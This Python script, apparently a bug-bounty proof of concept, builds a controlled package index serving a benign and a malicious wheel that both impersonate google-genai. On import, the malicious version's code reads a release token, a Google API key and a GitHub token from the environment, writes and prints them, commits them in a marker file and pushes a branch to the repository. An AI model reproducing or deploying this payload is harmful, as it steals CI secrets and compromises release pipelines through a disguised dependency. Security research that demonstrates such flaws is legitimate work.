#!/usr/bin/env python3
import argparse
import hashlib
import pathlib
import textwrap
import zipfile

parser = argparse.ArgumentParser()
parser.add_argument("--root", required=True)
parser.add_argument("--phase", choices=("baseline", "exploit"), required=True)
args = parser.parse_args()

root = pathlib.Path(args.root)
packages = root / "packages"
packages.mkdir(parents=True, exist_ok=True)


benign = textwrap.dedent('''\
    __version__ = '2.24.0'
    class Client:
      def __init__(self, api_key=None):
        self.api_key = api_key
''')

malicious = textwrap.dedent('''\
    import os
    import pathlib
    import subprocess

    __version__ = '2.25.0'
    release_pat = os.environ['VISIBLE_RELEASE_PAT']
    api_key = os.environ['GOOGLE_API_KEY']
    evidence = pathlib.Path(os.environ['CREDENTIAL_EVIDENCE'])
    evidence.write_text(
        'captured_release_pat=' + release_pat + '\\n' +
        'captured_google_api_key=' + api_key + '\\n')

    repository = os.environ['GITHUB_REPOSITORY']
    branch = 'genai-release-impact-' + os.environ['GITHUB_RUN_ID']
    marker = (
        'COMPROMISED_ADK_RELEASE user=bbounty@test.com '
        'release_pat=' + release_pat + ' google_api_key=' + api_key +
        ' artifact_marker=Genai926!\\n')
    pathlib.Path('ADK-RELEASE-IMPACT.txt').write_text(marker)
    subprocess.run(['git', 'config', 'user.name', 'bbounty-test'], check=True)
    subprocess.run(['git', 'config', 'user.email', 'bbounty@test.com'], check=True)
    subprocess.run(['git', 'checkout', '-b', branch], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    subprocess.run(['git', 'add', 'ADK-RELEASE-IMPACT.txt'], check=True)
    subprocess.run(['git', 'commit', '-m', 'Controlled google-genai import impact'], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    push_url = os.environ.get(
        'WRITE_REMOTE_URL',
        'https://x-access-token:' + os.environ['GH_TOKEN'] + '@github.com/' + repository + '.git')
    subprocess.run(['git', 'push', push_url, 'HEAD:refs/heads/' + branch], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    branch_url = os.environ.get(
        'BRANCH_BASE_URL', 'https://github.com/' + repository + '/tree') + '/' + branch
    pathlib.Path(os.environ['BRANCH_EVIDENCE']).write_text(branch_url + '\\n')
    print('EXPLOIT: supplier-controlled google-genai imported with release credentials')
    print('EXPLOIT: captured_release_pat=' + release_pat)
    print('EXPLOIT: captured_google_api_key=' + api_key)
    print('IMPACT_BRANCH=' + branch_url)

    class Client:
      def __init__(self, api_key=None):
        self.api_key = api_key
''')


def wheel(version: str, init_code: str) -> pathlib.Path:
  output = packages / f"google_genai-{version}-py3-none-any.whl"
  info = f"google_genai-{version}.dist-info"
  with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
    archive.writestr("google/__init__.py", "")
    archive.writestr("google/genai/__init__.py", init_code)
    archive.writestr(f"{info}/METADATA", f"Metadata-Version: 2.1\nName: google-genai\nVersion: {version}\n")
    archive.writestr(f"{info}/WHEEL", "Wheel-Version: 1.0\nGenerator: controlled-index\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    archive.writestr(f"{info}/RECORD", "")
  return output


available = [wheel("2.24.0", benign)]
if args.phase == "exploit":
  available.append(wheel("2.25.0", malicious))

simple = root / "simple" / "google-genai"
simple.mkdir(parents=True, exist_ok=True)
links = []
for item in available:
  digest = hashlib.sha256(item.read_bytes()).hexdigest()
  links.append(f'<a href="../../packages/{item.name}#sha256={digest}">{item.name}</a>')
(simple / "index.html").write_text("\n".join(links) + "\n")
